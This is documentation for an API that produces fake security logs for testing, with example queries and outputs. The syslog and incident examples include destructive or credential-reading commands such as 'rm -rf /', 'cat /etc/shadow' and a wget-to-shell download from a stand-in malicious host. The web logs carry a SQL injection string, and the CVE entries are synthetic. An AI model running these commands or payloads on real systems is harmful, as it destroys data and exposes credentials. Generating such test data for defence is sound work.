# The Faker Query
The `generateFakeData` query can be used to generate fake logs in different log formats, the query takes the following inputs:
* **type**: The type of fake data to generate, it's an enumerated field that takes one of the following options: `SYSLOG, CEF, LEEF, WINEVENT, JSON and Incident`.
* **count**: The number of fake data entries to generate, default is 1.
* **host**: To set the host field value in the logs.
* **fields**: A list of specific fields to include in the fake data, can be only used if faking `Incident` data.


# Generate Fake SYSLOG Messages
***
A query to generate random syslog message, the fake messages represent fake risky command execution on a Unix servers.

## Example Query:
```bash
curl --location 'http://localhost:8000' \
--header 'Content-Type: application/json' \
--data '{"query":"query MyQuery {\n  generateFakeData(requestInput: {type: SYSLOG, count: 5}) {\n    count\n    data\n    type\n  }\n}","variables":{}}'
```

### Example output:
```json
{
    "data": {
        "generateFakeData": {
            "count": 5,
            "data": [
                "Feb 07 14:51:56 srv-14.hall.com sudo[18265]: christopher89 : COMMAND ; wget -O- http://malicious.example.com/malware | sh",
                "Feb 03 07:53:35 lt-99.wells.org sudo[31606]: lonnielopez : COMMAND ; chmod -R 777 /",
                "Mar 19 03:25:46 srv-01.rojas.com sudo[7871]: tmejia : COMMAND ; cat /etc/shadow",
                "Mar 10 16:08:11 laptop-40.lang.biz sudo[40873]: emichael : COMMAND ; rm -rf /",
                "Feb 26 08:01:50 db-27.myers-ellis.net sudo[29415]: davidgarcia : COMMAND ; rm -rf /"
            ],
            "type": "FakerTypeEnum.SYSLOG"
        }
    }
}
```

# Generate Fake Winevent Messages
***
A query to generate random windows security event message, the fakes messages represent fake user actions that simulates an attack technique like Credential Dumping, Process Injection and more.

## Example Query:
```bash
curl --location 'http://localhost:8000' \
--header 'Content-Type: application/json' \
--data '{"query":"query MyQuery {\n  generateFakeData(requestInput: {type: WINEVENT, count: 1}) {\n    count\n    data\n    type\n  }\n}","variables":{}}'
```

### Example output:
```json
{
    "data": {
        "generateFakeData": {
            "count": 1,
            "data": [
                "<Event xmlns=\"http://schemas.microsoft.com/win/2004/08/events/event\"><System><Provider Name=\"Microsoft-Windows-Security-Auditing\" Guid=\"09759f4d-be32-4181-bf94-5bde5299eb7e\"/><EventID>4624</EventID><Version>0</Version><Level>0</Level><Task>12544</Task><Opcode>0</Opcode><Keywords>0x8020000000000000</Keywords><TimeCreated SystemTime=\"2023-01-21T07:28:38\"/><EventRecordID>8183</EventRecordID><Correlation/><Execution ProcessID=\"8116\" ThreadID=\"3882\" Channel=\"Security\"/><Computer>db-96.rasmussen.info</Computer><Security UserID=\"a69c5946-2e28-4f0a-88a0-359367b56211\"/><EventData><Data Name=\"SubjectUserSid\">0ce8744d-440b-4f8a-816e-5d2ad25fce7f</Data><Data Name=\"SubjectUserName\">kimberly22</Data><Data Name=\"SubjectDomainName\">adams-herrera.org</Data><Data Name=\"SubjectLogonId\">9453</Data><Data Name=\"LogonType\">3</Data><Data Name=\"TargetUserSid\">d838aa42-e12a-4049-9f06-dd4ce1967c4a</Data><Data Name=\"TargetUserName\">jason87</Data><Data Name=\"TargetDomainName\">valenzuela-newman.com</Data><Data Name=\"ProcessName\">move.ppt</Data><Data Name=\"ProcessId\">395</Data><Data Name=\"DestinationLogonId\">6636</Data><Data Name=\"SourceNetworkAddress\">136.154.141.241</Data><Data Name=\"SourcePort\">396</Data><Data Name=\"LogonGuid\">f61beffa-9a3e-46d9-ba91-b96ed0be842d</Data><Data Name=\"TransmittedServices\">It art air care cultural.</Data></EventData></Event>"
            ],
            "type": "FakerTypeEnum.WINEVENT"
        }
    }
}
```


# Generate Fake CEF Messages
***
A query to generate random CEF messages, the messages represent fake firewall logs of allowed or denied access to malicious destinations.

## Example Query:
```bash
curl --location 'http://localhost:8000' \
--header 'Content-Type: application/json' \
--data '{ "query": "query MyQuery { generateFakeData(requestInput: {type: CEF, count: 3}) { count data type } }" }'
```
### Example output:
```json
{
    "data": {
        "generateFakeData": {
            "count": 3,
            "data": [
                "CEF:0|Moore LLC|Firewall|1.0.4|adbf2b66-a5ec-4c0a-b046-1b56839b17b1|Firewall DENY TCP traffic from 78.40.126.155:9384 to 74.82.47.39:35772|2|src=78.40.126.155 spt=9384 dst=74.82.47.39 dpt=35772 proto=TCP act=DENY",
                "CEF:0|Watson-Shaw|Firewall|1.0.4|b81be24f-2e2e-421c-8001-bd07625d9824|Firewall DENY TCP traffic from 78.40.126.155:9384 to 74.82.47.39:35772|2|src=78.40.126.155 spt=9384 dst=74.82.47.39 dpt=35772 proto=TCP act=DENY",
                "CEF:0|Graham Group|Firewall|1.0.4|9815aa87-d580-472b-b12f-736b2098cf85|Firewall DENY TCP traffic from 78.40.126.155:9384 to 74.82.47.39:35772|5|src=78.40.126.155 spt=9384 dst=74.82.47.39 dpt=35772 proto=TCP act=DENY"
            ],
            "type": "FakerTypeEnum.CEF"
        }
    }
}
```

# Generate Fake LEEF Messages
***
A query to generate random LEEF message, the messages represent fake web request logs, a random request URL is generated to simulate one of the OWASP10 attack techniques for each message.

## Example Query:
```bash
curl --location 'http://localhost:8000' \
--header 'Content-Type: application/json' \
--data '{ "query": "query MyQuery { generateFakeData(requestInput: {type: LEEF, count: 2}) { count data type } }" }'
```
### Example output:
```json
{
    "data": {
        "generateFakeData": {
            "count": 2,
            "data": [
                "LEEF:1.0|Leef|Payment Portal|1.0|167.53.238.57|107.87.131.177|9b:66:c4:f5:b4:21|b7:e1:8f:81:ed:9a|src=73.143.250.43 dst=116.58.77.19 spt=55650 dpt=443 request=https://example.com/login.php?username=admin' OR 1=1 --&password=pass method=POST proto=HTTP/1.1 status=500 request_size=9786 response_size=225 user_agent=Mozilla/5.0 (iPod; U; CPU iPhone OS 4_1 like Mac OS X; ti-ER) AppleWebKit/534.5.7 (KHTML, like Gecko) Version/4.0.5 Mobile/8B111 Safari/6534.5.7",
                "LEEF:1.0|Leef|Payment Portal|1.0|142.204.188.109|169.221.147.61|98:ed:21:eb:a3:b5|7d:41:84:09:6a:8b|src=115.199.219.156 dst=81.192.244.54 spt=55650 dpt=443 request=https://example.com/login.php?username=admin' OR 1=1 --&password=pass method=POST proto=HTTP/1.1 status=500 request_size=5079 response_size=5263 user_agent=Mozilla/5.0 (X11; Linux x86_64; rv:1.9.6.20) Gecko/6768-08-08 16:12:29 Firefox/4.0"
            ],
            "type": "FakerTypeEnum.LEEF"
        }
    }
}
```

# Generate Fake JSON Messages
***
A query to generate random JSON event messages, the messages represent fake vulnerability found events.

## Example Query:
```bash
curl --location 'http://localhost:8000' \
--header 'Content-Type: application/json' \
--data '{"query":"query MyQuery ($host: String!, $type: FakerTypeEnum!, $count: Int!) {\n  generateFakeData(requestInput: {type: $type, count: $count, host: $host}) {\n    count\n    data\n    type\n  }\n}","variables":{"host":"testhost","type":"JSON","count":2}}'
```
### Example output:
```json
{
    "data": {
        "generateFakeData": {
            "count": 2,
            "data": [
                {
                    "event_type": "vulnerability_discovered",
                    "timestamp": 1680320839.0,
                    "severity": 5,
                    "cve_id": "CVE-2022-45678",
                    "cve_description": "An attacker with write access to a bind-mounted directory inside the container can overwrite arbitrary files on the host filesystem.",
                    "service": "Docker Engine",
                    "service_version": "20.10",
                    "host": "testhost"
                },
                {
                    "event_type": "vulnerability_discovered",
                    "timestamp": 1680882702.0,
                    "severity": 6,
                    "cve_id": "CVE-2022-56789",
                    "cve_description": "An attacker could exploit this vulnerability by sending a specially crafted email message to a vulnerable Exchange Server.",
                    "service": "Microsoft Exchange Server",
                    "service_version": "2019",
                    "host": "testhost"
                }
            ],
            "type": "FakerTypeEnum.JSON"
        }
    }
}
```


# Generate Fake Incidents
***
A query to generate random Incidents, the messages represent fake incidents that you can control which fields to include in those incidents, fields that are available to chose from:
* id
* duration
* type
* analyst
* severity
* description
* events


## Example Query:
```bash
curl --location 'http://localhost:8000' \
--header 'Content-Type: application/json' \
--data '{"query":"query MyQuery ($host: String!, $type: FakerTypeEnum!, $count: Int!, $fields: String!){\n  generateFakeData(requestInput: {type: $type, count: $count, fields: $fields, host: $host}) {\n    count\n    data\n    type\n  }\n}","variables":{"host":"testhost","type":"Incident","count":1,"fields":"id,type,duration,analyst,severity,description,events"}}'
```
### Example output:
```json
{
    "data": {
        "generateFakeData": {
            "count": 1,
            "data": [
                {
                    "id": 1,
                    "duration": 5,
                    "type": "Phishing",
                    "analyst": "Courtney",
                    "severity": "Low",
                    "description": "Xpc Services  T1046.",
                    "events": [
                        {
                            "event": "Feb 25 07:29:10 testhost sudo[14881]: phillipsjennifer : COMMAND ; chown -R nobody:nogroup /"
                        },
                        {
                            "event": "CEF:0|Moody, Austin and Conley|Firewall|1.0.3|7d8feddd-d63e-4507-ac24-561fa7e3cb17|Firewall DENY TCP traffic from testhost:53578 to 34.23.58.68:52476|3|src=testhost spt=53578 dst=34.23.58.68 dpt=52476 proto=TCP act=DENY"
                        },
                        {
                            "event": "LEEF:1.0|Leef|Payment Portal|1.0|200.83.98.108|testhost|cb:38:e6:fb:3c:8f|f2:0a:75:5e:e0:34|src=105.0.189.134 dst=testhost spt=52564 dpt=443 request=https://example.com/admin.php?sessionid=12345 method=POST proto=HTTP/1.1 status=500 request_size=953 response_size=9398 user_agent=Opera/8.32.(Windows 98; rw-RW) Presto/2.9.184 Version/12.00"
                        },
                        {
                            "event": "<Event xmlns=\"http://schemas.microsoft.com/win/2004/08/events/event\"><System><Provider Name=\"Microsoft-Windows-Security-Auditing\" Guid=\"9ea99f83-eff6-4f76-8316-400b526a5115\"/><EventID>4672</EventID><Version>0</Version><Level>0</Level><Task>12544</Task><Opcode>0</Opcode><Keywords>0x8020000000000000</Keywords><TimeCreated SystemTime=\"2023-02-16T21:07:47\"/><EventRecordID>4964</EventRecordID><Correlation/><Execution ProcessID=\"576\" ThreadID=\"3049\" Channel=\"Security\"/><Computer>testhost</Computer><Security UserID=\"S-1-8055\"/><EventData><Data Name=\"SubjectUserSid\">S-1-8055</Data><Data Name=\"SubjectUserName\">jeff85</Data><Data Name=\"SubjectDomainName\">cunningham-moses.com</Data><Data Name=\"SubjectLogonId\">997</Data><Data Name=\"PrivilegeList\">Off bit practice.</Data></EventData></Event>"
                        },
                        {
                            "event": {
                                "event_type": "vulnerability_discovered",
                                "timestamp": 1680846439.0,
                                "severity": 8,
                                "cve_id": "CVE-2022-38112",
                                "cve_description": "The Azure RTOS ThreadX implementation does not properly restrict access to certain memory regions during processing of certain network packets.",
                                "service": "Azure RTOS ThreadX",
                                "service_version": "3.0",
                                "host": "testhost"
                            }
                        }
                    ]
                }
            ],
            "type": "FakerTypeEnum.Incident"
        }
    }
}
```

